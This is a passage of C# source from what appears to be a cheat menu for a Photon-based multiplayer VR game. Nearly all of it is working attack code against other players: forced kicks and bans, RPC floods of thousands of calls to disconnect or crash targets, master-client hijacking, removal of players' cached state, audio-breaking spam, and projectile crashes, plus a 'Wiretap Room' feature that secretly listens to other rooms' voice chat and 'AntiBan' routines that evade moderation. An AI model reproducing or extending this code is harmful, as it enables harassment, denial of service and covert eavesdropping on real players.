            groupJoinSendData[1] = ManagerRegistry.PhotonNetworkController.keyStr;
            NetEventOptions netEventOptions = new NetEventOptions { TargetActors = new[] { player.ActorNumber } };

            if (friendCollider.playerIDsCurrentlyTouching.Contains(PhotonNetwork.LocalPlayer.UserId) && friendCollider.playerIDsCurrentlyTouching.Contains(player.UserId) && player != PhotonNetwork.LocalPlayer)
                RoomSystem.SendEvent(4, groupJoinSendData, netEventOptions, false);
            else if (!friendCollider.playerIDsCurrentlyTouching.Contains(PhotonNetwork.LocalPlayer.UserId))
                Notifications.SendFormat("red", "ERROR", "You are not in stump.");
        }

        public static IEnumerator StumpKickDelay(Action action, Action action2, float extraDelay = 0f, bool changeQueue = false)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Clear();
            yield return new WaitForSeconds(extraDelay);

            bool joinedRoomPatchEnabled = JoinedRoom.enabled;

            string queueArchive = References.Computer.currentQueue;
            if (changeQueue)
                References.Computer.currentQueue = RandomString();

            action?.Invoke();
            yield return new WaitForSeconds(0.3f);
            action2?.Invoke();
            yield return new WaitForSeconds(1f);

            if (changeQueue)
                References.Computer.currentQueue = queueArchive;

            yield return new WaitForSeconds(30f);

            JoinedRoom.enabled = joinedRoomPatchEnabled;
        }

        public static void CreateKickRoom()
        {
            if (rejoinOnKick)
            {
                Libraries.Networking.Rooms.BroadcastRoom(specificRoom ?? RandomString(), true, ManagerRegistry.PhotonNetworkController.keyToFollow, ManagerRegistry.PhotonNetworkController.shuffler);
                Room.Reconnect();

                return;
            }

            Libraries.Networking.Rooms.CreateRoom(specificRoom ?? RandomString(), kickToPublic, 0, JoinType.JoinWithNearby, true);
        }

        public static void StumpKickGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                NetPlayer player = GetPlayerFromVRRig(gunTarget);
                kickDelay = Time.time + 0.5f;

                if (!References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(player.UserId))
                {
                    Notifications.SendFormat("red", "ERROR", "The player must be in stump.");
                    return;
                }

                if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
                {
                    Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                    return;
                }

                Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
                {
                    ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                    ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                    NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(player));
                    RPCProtection();
                }, () =>
                {
                    CreateKickRoom();
                }));
            }, new GunLibrary.GunSettings { when = () => Time.time > kickDelay });
        }

        public static void StumpKickAll()
        {
            if (Networking.InRoom)
            {
                if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
                {
                    Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                    return;
                }

                Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
                {
                    ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                    ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                    foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(rig.GetPlayer().UserId)))
                        NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(rig.GetPlayer()));

                    RPCProtection();
                }, () =>
                {
                    CreateKickRoom();
                }));
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a room.");
        }

        public static void StumpAntiBan()
        {
            if (!Networking.InRoom)
            {
                Notifications.SendFormat("red", "ERROR", "You are not in a room.");
                return;
            }

            if (!ManagerRegistry.NetworkSystem.SessionIsPrivate)
            {
                Notifications.SendFormat("red", "ERROR", "You must be in a private room.");
                return;
            }

            Coroutines.instance.StartCoroutine(StumpKickDelay(() =>
            {
                ManagerRegistry.PhotonNetworkController.shuffler = Random.Range(0, 99).ToString().PadLeft(2, '0') + Random.Range(0, 99999999).ToString().PadLeft(8, '0');
                ManagerRegistry.PhotonNetworkController.keyStr = Random.Range(0, 99999999).ToString().PadLeft(8, '0');

                foreach (VRRig rig in Players.ActiveRigs.Where(rig => !rig.IsLocal() && References.Computer.friendJoinCollider.playerIDsCurrentlyTouching.Contains(rig.GetPlayer().UserId)))
                    NearbyFollowCommand(References.Computer.friendJoinCollider, NetPlayerToPlayer(rig.GetPlayer()));

                RPCProtection();
            }, () =>
            {
                CreateKickRoom();
                Coroutines.instance.StartCoroutine(AntiBanRoomDelay());
            }));
        }

        public static void ElevatorKickGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                elevatorKickDelay = Time.time + 0.5f;

                if (PhotonNetwork.IsMasterClient)
                    SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { gunTarget.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                else
                    ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                RPCProtection();
            }, new GunLibrary.GunSettings { when = () => Time.time > elevatorKickDelay });
        }

        public static void ElevatorKickAll()
        {
            if (PhotonNetwork.IsMasterClient)
                SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { Receivers = ReceiverGroup.Others }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 2, GRElevatorManager.LowestActorNumberInElevator());
            else
                ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });
        }

        public static void ElevatorKickAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    if (PhotonNetwork.IsMasterClient)
                        SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { nearbyPlayer.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                    else
                        ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                    RPCProtection();
                }
            }
        }

        public static void ElevatorKickOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                foreach (VRRig rig in touchedPlayers)
                {
                    if (PhotonNetwork.IsMasterClient)
                        SendTimedRPC(ManagerRegistry.GRElevatorManager.photonView, -750, "RemoteActivateTeleport", new RaiseEventOptions { TargetActors = new[] { rig.GetPlayer().ActorNumber } }, (int)ManagerRegistry.GRElevatorManager.currentLocation, 3, GRElevatorManager.LowestActorNumberInElevator());
                    else
                        ManagerRegistry.GRElevatorManager.SendRPC("RemoteElevatorButtonPress", RpcTarget.MasterClient, new[] { 3, (int)ManagerRegistry.GRElevatorManager.currentLocation });

                    RPCProtection();
                }
            }
        }

        public static void CreatePeerBase()
        {
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.TransportProtocol = ConnectionProtocol.Tcp;
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.peerBase = new TPeer()
            {
                DoFraming = true,
                photonPeer = ManagerRegistry.NetworkingClient.LoadBalancingPeer,
                usedTransportProtocol = ConnectionProtocol.Tcp
            };
        }

        public static void UnloadPeerBase()
        {
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.TransportProtocol = ConnectionProtocol.Udp;
            ManagerRegistry.NetworkingClient.LoadBalancingPeer.peerBase = new EnetPeer
            {
                photonPeer = ManagerRegistry.NetworkingClient.LoadBalancingPeer,
                usedTransportProtocol = ConnectionProtocol.Udp
            };

            // Spy Room swaps the PUN transport while connected, so the game's network state machine is left
            // stuck (it still thinks it is in the room). ReturnToSinglePlayer would then hang on its state
            // check, skip SinglePlayerStarted, and leave every rig frozen. Force a clean teardown instead.
            if (PhotonNetwork.InRoom || PhotonNetwork.NetworkClientState != ClientState.Disconnected)
                PhotonNetwork.Disconnect();

            if (ManagerRegistry.NetworkSystem is NetworkSystemPUN networkSystemPun)
                networkSystemPun.ResetSystem();

            VRRigCache.Instance?.OnLeftRoom();
        }

        #region Wiretap Room
        public static bool wiretapping;
        private static readonly List<GameObject> wiretapSpeakers = new List<GameObject>();
        private static Coroutine wiretapCoroutine;
        private static bool wiretapPrevAutoConnect;
        private static bool wiretapPrevAutoLeave;
        private static bool wiretapPrevTransmit;

        public static void PromptWiretapRoom()
        {
            PromptText("What room would you like to wiretap? This joins only its voice room, not the game room.", () => StartWiretap(keyboardInput.ToUpper()), () => Manager.Toggle("Wiretap Room"), "Done", "Cancel");
        }

        public static void StartWiretap(string roomCode)
        {
            if (wiretapping)
                return;

            if (string.IsNullOrWhiteSpace(roomCode))
            {
                Notifications.SendFormat("red", "ERROR", "You must enter a room code.");
                Manager.Toggle("Wiretap Room");
                return;
            }

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice == null)
            {
                Notifications.SendFormat("red", "ERROR", "The voice client is not available.");
                Manager.Toggle("Wiretap Room");
                return;
            }

            if (!voice.Client.InRoom)
                DestroyWiretapSpeakers();

            wiretapping = true;
            wiretapPrevAutoConnect = voice.AutoConnectAndJoin;
            wiretapPrevAutoLeave = voice.AutoLeaveAndDisconnect;
            voice.AutoConnectAndJoin = false;
            voice.AutoLeaveAndDisconnect = false;

            if (voice.PrimaryRecorder != null)
            {
                wiretapPrevTransmit = voice.PrimaryRecorder.TransmitEnabled;
                voice.PrimaryRecorder.TransmitEnabled = false;
            }

            // The remote voice userData is a PhotonView id from the target's own PUN room, which we are not in,
            // so the default factory finds nothing. A bare speaker links and plays the stream regardless.
            voice.SpeakerFactory = (playerId, voiceId, userData) => CreateWiretapSpeaker(voice, playerId, voiceId);

            if (wiretapCoroutine != null)
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
            wiretapCoroutine = Coroutines.instance.StartCoroutine(WiretapJoinRoutine(voice, roomCode + PhotonVoiceNetwork.VoiceRoomNameSuffix));

            Notifications.SendFormat("purple", "WIRETAP", $"Connecting to the voice room of {roomCode}...");
        }

        public static void StopWiretap()
        {
            if (!wiretapping)
                return;

            wiretapping = false;

            if (wiretapCoroutine != null)
            {
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
                wiretapCoroutine = null;
            }

            PhotonVoiceNetwork voice = ManagerRegistry.PhotonVoiceNetwork;
            if (voice == null)
            {
                DestroyWiretapSpeakers();
                return;
            }

            voice.SpeakerFactory = null;

            if (voice.PrimaryRecorder != null)
                voice.PrimaryRecorder.TransmitEnabled = wiretapPrevTransmit;

            voice.AutoConnectAndJoin = wiretapPrevAutoConnect;
            voice.AutoLeaveAndDisconnect = wiretapPrevAutoLeave;

            wiretapCoroutine = Coroutines.instance.StartCoroutine(RestoreVoiceRoutine(voice));

            Notifications.SendFormat("red", "WIRETAP", "Stopped wiretapping.");
        }

        // Called when the game tears down its voice object (leaving the PUN room or returning to single player).
        // The wiretap voice client is that object, so the tap is already dead; just clear our state and the toggle.
        public static void HandleWiretapLost()
        {
            if (!wiretapping)
                return;

            wiretapping = false;

            if (wiretapCoroutine != null)
            {
                Coroutines.instance.StopCoroutine(wiretapCoroutine);
                wiretapCoroutine = null;
            }

            wiretapSpeakers.Clear();

            Module module = Manager.GetIndex("Wiretap Room");
            if (module != null && module.enabled)
                module.enabled = false;

            Notifications.SendFormat("red", "WIRETAP", "Wiretap stopped because the voice client was reset.");
        }

        private static Speaker CreateWiretapSpeaker(PhotonVoiceNetwork voice, int playerId, byte voiceId)
        {
            GameObject speakerObject = new GameObject($"Wiretap Speaker {playerId}/{voiceId}");
            speakerObject.transform.SetParent(voice.transform, false);

            Speaker speaker = speakerObject.AddComponent<Speaker>();
            speaker.OnRemoteVoiceRemoveAction = removed =>
            {
                if (removed != null && removed.gameObject != null)
                {
                    wiretapSpeakers.Remove(removed.gameObject);
                    UnityEngine.Object.Destroy(removed.gameObject);
                }
            };

            AudioSource source = speakerObject.GetComponent<AudioSource>();
            source.spatialBlend = 0f;
            source.playOnAwake = false;

            wiretapSpeakers.Add(speakerObject);
            return speaker;
        }

        private static void DestroyWiretapSpeakers()
        {
            foreach (GameObject speaker in wiretapSpeakers)
                if (speaker != null)
                    UnityEngine.Object.Destroy(speaker);
            wiretapSpeakers.Clear();
        }

        private static IEnumerator WiretapJoinRoutine(PhotonVoiceNetwork voice, string voiceRoomName)
        {
            if (voice.Client.LoadBalancingPeer.PeerState == PeerStateValue.Disconnected)
            {
                AppSettings settings = new AppSettings();
                PhotonNetwork.PhotonServerSettings.AppSettings.CopyTo(settings);
                if (!string.IsNullOrEmpty(PhotonNetwork.CloudRegion))
                    settings.FixedRegion = PhotonNetwork.CloudRegion;

                if (PhotonNetwork.AuthValues != null)
                    voice.Client.AuthValues = PhotonNetwork.AuthValues.CopyTo(new AuthenticationValues());
                voice.Client.AuthMode = PhotonNetwork.NetworkingClient.AuthMode;
                voice.Client.EncryptionMode = PhotonNetwork.NetworkingClient.EncryptionMode;
                voice.Client.SerializationProtocol = PhotonNetwork.NetworkingClient.SerializationProtocol;

                voice.ConnectUsingSettings(settings);
            }

            float deadline = Time.time + 10f;
            while (wiretapping && voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Joined && Time.time < deadline)
                yield return null;
            if (!wiretapping)
                yield break;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                deadline = Time.time + 10f;
                while (wiretapping && voice.Client.InRoom && Time.time < deadline)
                    yield return null;
                if (!wiretapping)
                    yield break;
            }

            deadline = Time.time + 10f;
            while (wiretapping && voice.ClientState != ClientState.ConnectedToMasterServer && Time.time < deadline)
                yield return null;
            if (!wiretapping)
                yield break;

            if (!voice.Client.OpJoinRoom(new EnterRoomParams { RoomName = voiceRoomName }))
            {
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
                yield break;
            }

            deadline = Time.time + 10f;
            while (wiretapping && !voice.Client.InRoom && Time.time < deadline)
                yield return null;

            if (!wiretapping)
                yield break;

            if (voice.Client.InRoom)
                Notifications.SendFormat("green", "WIRETAP", $"Listening to voice room {voiceRoomName.Substring(0, voiceRoomName.Length - PhotonVoiceNetwork.VoiceRoomNameSuffix.Length)}.");
            else
                Notifications.SendFormat("red", "ERROR", "Could not join that voice room. Check the code.");
        }

        private static IEnumerator RestoreVoiceRoutine(PhotonVoiceNetwork voice)
        {
            float deadline = Time.time + 15f;

            // Let any in-flight join settle before leaving, otherwise the leave can be ignored.
            while (Time.time < deadline && (voice.ClientState == ClientState.Joining || voice.ClientState == ClientState.JoiningLobby ||
                   voice.ClientState == ClientState.ConnectingToMasterServer || voice.ClientState == ClientState.ConnectingToGameServer))
                yield return null;

            if (voice.Client.InRoom)
            {
                voice.Client.OpLeaveRoom(false);
                while (voice.Client.InRoom && Time.time < deadline)
                    yield return null;
            }

            DestroyWiretapSpeakers();

            if (PhotonNetwork.InRoom)
            {
                while (voice.ClientState != ClientState.ConnectedToMasterServer && voice.ClientState != ClientState.Disconnected && Time.time < deadline)
                    yield return null;

                if (voice.ClientState == ClientState.ConnectedToMasterServer)
                    voice.Client.OpJoinOrCreateRoom(new EnterRoomParams
                    {
                        RoomName = PhotonNetwork.CurrentRoom.Name + PhotonVoiceNetwork.VoiceRoomNameSuffix,
                        RoomOptions = new RoomOptions { IsVisible = false, PublishUserId = true }
                    });
            }
            else if (voice.Client.IsConnected)
                voice.Disconnect();
        }
        #endregion

        public static void ShuttleFollowCommand(Player player)
        {
            ManagerRegistry.PhotonNetworkController.FriendIDList.Add(player.UserId);

            object[] groupJoinSendData = new object[2];
            groupJoinSendData[0] = ManagerRegistry.PhotonNetworkController.shuffler;
            groupJoinSendData[1] = ManagerRegistry.PhotonNetworkController.keyStr;
            NetEventOptions netEventOptions = new NetEventOptions { TargetActors = new[] { player.ActorNumber } };

            RoomSystem.SendEvent(11, groupJoinSendData, netEventOptions, false);
        }
        public static IEnumerator ClearOverride()
        {
            yield return new WaitUntil(() => !Networking.InRoom);
            ViewSerialization.OverrideSerialization = null;

            wipeOverride = null;
        }

        public static void KickAllInParty()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = false;
                Libraries.Networking.Rooms.JoinRoom(Libraries.Networking.Rooms.RandomRoomName(), JoinType.ForceJoinWithParty);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Notifications.SendFormat("purple", "PARTY", "Kicking " + amountPartying + " party members, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }

        public static void PartyAntiBan()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = false;
                Libraries.Networking.Rooms.CreateRoom(Libraries.Networking.Rooms.RandomRoomName(), false, roomJoinType: JoinType.ForceJoinWithParty, isModded: true);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Coroutines.instance.StartCoroutine(AntiBanRoomDelay());
                Notifications.SendFormat("purple", "PARTY", "Sending " + amountPartying + " party members to a modded lobby, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }

        public static void BanAllInParty()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty)
            {
                partyLastCode = PhotonNetwork.CurrentRoom.Name;
                waitForPlayerJoin = true;
                Libraries.Networking.Rooms.JoinRoom(References.Computer.anywhereTwoWeek[Random.Range(0, References.Computer.anywhereTwoWeek.Length)], JoinType.ForceJoinWithParty);
                partyTime = Time.time + 0.25f;
                partyKickReconnecting = false;
                amountPartying = ManagerRegistry.FriendshipGroupDetection.myPartyMemberIDs.Count - 1;
                Notifications.SendFormat("purple", "PARTY", "Banning " + amountPartying + " party members, please be patient..");
            }
            else
                Notifications.SendFormat("red", "ERROR", "You are not in a party.");
        }
        public static IEnumerator PartyKickDelay(bool ban)
        {
            yield return new WaitForSeconds(0.25f);

            if (ban)
                BanAllInParty();
            else
                KickAllInParty();

            Coroutine thisCoroutine = partyKickDelayCoroutine;
            partyKickDelayCoroutine = null;

            Coroutines.instance.StopCoroutine(thisCoroutine);
        }
        public static void AutoPartyKick()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && !previousInParty)
                partyKickDelayCoroutine ??= Coroutines.instance.StartCoroutine(PartyKickDelay(false));

            previousInParty = ManagerRegistry.FriendshipGroupDetection.IsInParty;
        }

        public static void AutoPartyBan()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && !previousInParty)
                partyKickDelayCoroutine ??= Coroutines.instance.StartCoroutine(PartyKickDelay(true));

            previousInParty = ManagerRegistry.FriendshipGroupDetection.IsInParty;
        }
        public static void PartyBreakNetworkTriggers()
        {
            if (ManagerRegistry.FriendshipGroupDetection.IsInParty && Time.time > breakDelay)
            {
                breakDelay = Time.time + 1f;
                ManagerRegistry.FriendshipGroupDetection.photonView.RPC("PartyMemberIsAboutToGroupJoin", RpcTarget.All, Array.Empty<object>());
            }
        }

        public static void PartyKickGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                    OptimizeEvents = true;

                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        if (lockTarget == null && ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(gunTarget.GetPlayer().UserId))
                        {
                            for (int i = 0; i < 3970; i++)
                                ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", gunTarget.GetPhotonPlayer(),
                                    new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                            RPCProtection();
                        }

                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    OptimizeEvents = false;
                    if (gunLocked)
                        gunLocked = false;
                }
            });
        }

        public static void PartyKickAll()
        {
            ViewSerialization.OverrideSerialization = () => false;

            if (Time.time > kickDelay)
            {
                kickDelay = Time.time + 10f;
                for (int i = 0; i < 3950; i++)
                    ManagerRegistry.FriendshipGroupDetection.photonView.RPC
                    (
                        "RequestPartyGameMode",
                        new RaiseEventOptions
                        {
                            TargetActors =
                            ManagerRegistry.NetworkSystem.PlayerListOthers
                                .Where(plr => ManagerRegistry.FriendshipGroupDetection.IsInMyGroup(plr.UserId))
                                .Select(plr => plr.ActorNumber).ToArray()
                        },
                        new object[]
                        {
                            GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)]
                        }
                    );

                RPCProtection();
            }
        }

        public static void PartyKickAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                ViewSerialization.OverrideSerialization = () => false;
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    for (int i = 0; i < 3950; i++)
                        ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", nearbyPlayer.GetPhotonPlayer(),
                            new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                    RPCProtection();
                }
            }
            else
                OptimizeEvents = false;
        }

        public static void PartyKickOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                ViewSerialization.OverrideSerialization = () => false;
                foreach (VRRig rig in touchedPlayers)
                {
                    for (int i = 0; i < 3950; i++)
                        ManagerRegistry.FriendshipGroupDetection.photonView.RPC("RequestPartyGameMode", rig.GetPhotonPlayer(),
                            new object[] { GameMode.gameModeKeyByName.Keys.ToArray()[Random.Range(0, GameMode.gameModeKeyByName.Keys.Count)] });

                    RPCProtection();
                }
            }
            else
                OptimizeEvents = false;
        }
        public static void SetMasterClient(bool skip = false)
        {
            if (Networking.IsMasterClient)
                return;
            if (PhotonNetwork.PlayerList.Length > 5)
            {
                if (!skip)
                    Notifications.SendFormat("red", "ERROR", $"{PhotonNetwork.PlayerList.Length - 5} people must leave for this mod to work.");
                return;
            }
            if (Time.time > setMasterDelay)
            {
                PhotonNetwork.SetMasterClient(PhotonNetwork.LocalPlayer);
                setMasterDelay = Time.time + 5f;
            }
        }

        public static void SetMasterClientGun()
        {
            GunLibrary.Target(lockTarget =>
            {
                if (Time.time > setMasterDelay)
                {
                    PhotonNetwork.SetMasterClient(NetPlayerToPlayer(GetPlayerFromVRRig(lockTarget)));
                    setMasterDelay = Time.time + 5f;
                }
            }, new GunLibrary.GunSettings { locks = true });
        }

        public static void SetRoomStatus(bool status)
        {
            Dictionary<byte, object> dictionary = new Dictionary<byte, object>
            {
                { OperationCode.GetProperties, new Hashtable { { GamePropertyKey.IsOpen, status }, { GamePropertyKey.IsVisible, status }, { GamePropertyKey.MaxPlayers, status ? 0 : ManagerRegistry.PhotonNetworkController.currentJoinTrigger.GetRoomSize(SubscriptionManager.IsLocalSubscribed()) } } },
                { OperationCode.AuthenticateOnce, null }
            };

            PhotonNetwork.CurrentRoom.LoadBalancingClient.LoadBalancingPeer.SendOperation(
                OperationCode.SetProperties,
                dictionary,
                SendOptions.SendReliable
            );
            ManagerRegistry.GorillaScoreboardTotalUpdater.UpdateActiveScoreboards();
        }

        public static void DestroyGun()
        {
            GunLibrary.Target(gunTarget =>
            {
                DestroyPlayer(NetPlayerToPlayer(GetPlayerFromVRRig(gunTarget)));
                destroyDelay = Time.time + 0.5f;
            }, new GunLibrary.GunSettings { when = () => Time.time > destroyDelay });
        }

        public static void DestroyAll()
        {
            foreach (Player player in PhotonNetwork.PlayerListOthers)
                DestroyPlayer(player);
        }

        public static void DestroyAura()
        {
            if (!Networking.InRoom) return;
            List<VRRig> nearbyPlayers = new List<VRRig>();

            foreach (VRRig vrrig in Players.ActiveRigs)
            {
                if (Vector3.Distance(vrrig.transform.position, References.LocalRig.transform.position) < 4 && !vrrig.IsLocal())
                    nearbyPlayers.Add(vrrig);
                else if (nearbyPlayers.Contains(vrrig))
                    nearbyPlayers.Remove(vrrig);
            }

            if (nearbyPlayers.Count > 0)
            {
                foreach (VRRig nearbyPlayer in nearbyPlayers)
                {
                    DestroyPlayer(NetPlayerToPlayer(GetPlayerFromVRRig(nearbyPlayer)));
                }
            }
        }

        public static void DestroyOnTouch()
        {
            if (!Networking.InRoom) return;

            List<VRRig> touchedPlayers = new List<VRRig>();

            foreach (VRRig rig in Players.ActiveRigs)
            {
                if (!rig.IsLocal())
                {
                    if (rig.IsBeingTouched())
                    {
                        touchedPlayers.Add(rig);
                    }
                }
            }

            if (touchedPlayers.Count > 0)
            {
                foreach (VRRig rig in touchedPlayers)
                {
                    DestroyPlayer(NetPlayerToPlayer(rig.GetPlayer()));
                }
            }
        }

        public static void DestroyPlayer(NetPlayer player) =>
            PhotonNetwork.OpRemoveCompleteCacheOfPlayer(player.ActorNumber);

        public static void SetStatus(RoomSystem.StatusEffects state, RaiseEventOptions reo)
        {
            if (!Networking.IsMasterClient)
                Notifications.SendFormat("red", "ERROR", "You are not master client.");
            else
            {
                object[] statusSendData = new object[1];
                statusSendData[0] = (int)state;
                object[] sendEventData = new object[3];
                sendEventData[0] = ManagerRegistry.NetworkSystem.ServerTimestamp;
                sendEventData[1] = (byte)2;
                sendEventData[2] = statusSendData;
                PhotonNetwork.RaiseEvent(Constants.Network.ROOM_SYSTEM, sendEventData, reo, SendOptions.SendUnreliable);
            }
        }

        public static void BreakAudioGun()
        {
            GunLibrary.Aim(GunData =>
            {
                RaycastHit Ray = GunData.Ray;

                if (gunLocked && lockTarget != null)
                {
                    References.MyRigView?.SendRPC("RPC_PlayHandTap", lockTarget.GetPlayer(), 111, false, 0.1f);
                    RPCProtection();
                }
                if (GetGunInput(true))
                {
                    VRRig gunTarget = Ray.collider?.GetComponentInParent<VRRig>();
                    if (gunTarget && !gunTarget.IsLocal())
                    {
                        gunLocked = true;
                        lockTarget = gunTarget;
                    }
                }
            }, new GunLibrary.GunSettings
            {
                onIdle = () =>
                {
                    if (gunLocked)
                    {
                        gunLocked = false;
                        References.LocalRig.enabled = true;
                    }
                }
            });
        }

        public static void BreakAudioAll()
        {
            if (rightTrigger > 0.5f)
            {
                References.MyRigView?.SendRPC("RPC_PlayHandTap", RpcTarget.Others, 111, false, 0.1f);
            }
        }

        #region Player-target gun variants
        // One-shot versions of the gun mods that act on a specific player, used by the Players tab.

        public static void BarrelFlingPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + Vector3.down * 0.2f, Vector3.up * 15000, Random.rotation, new RaiseEventOptions { TargetActors = new[] { target.ActorNumber } });
        }

        public static void BarrelObliteratePlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + Vector3.down * 0.2f, rig.bodyTransform.up * int.MaxValue, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { target.ActorNumber } });
        }

        public static void BarrelCrashPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
            ThrowableProjectiles.SendBarrelProjectile(rig.transform.position + Vector3.down * 0.2f, rig.bodyTransform.up * 10000f, Quaternion.Euler(Random.Range(0, 360), Random.Range(0, 360), Random.Range(0, 360)), new RaiseEventOptions { TargetActors = new[] { target.ActorNumber } });
        }

        public static void BarrelKickPlayer(NetPlayer target)
        {
            VRRig rig = GetVRRigFromPlayer(target);
            if (rig == null) return;
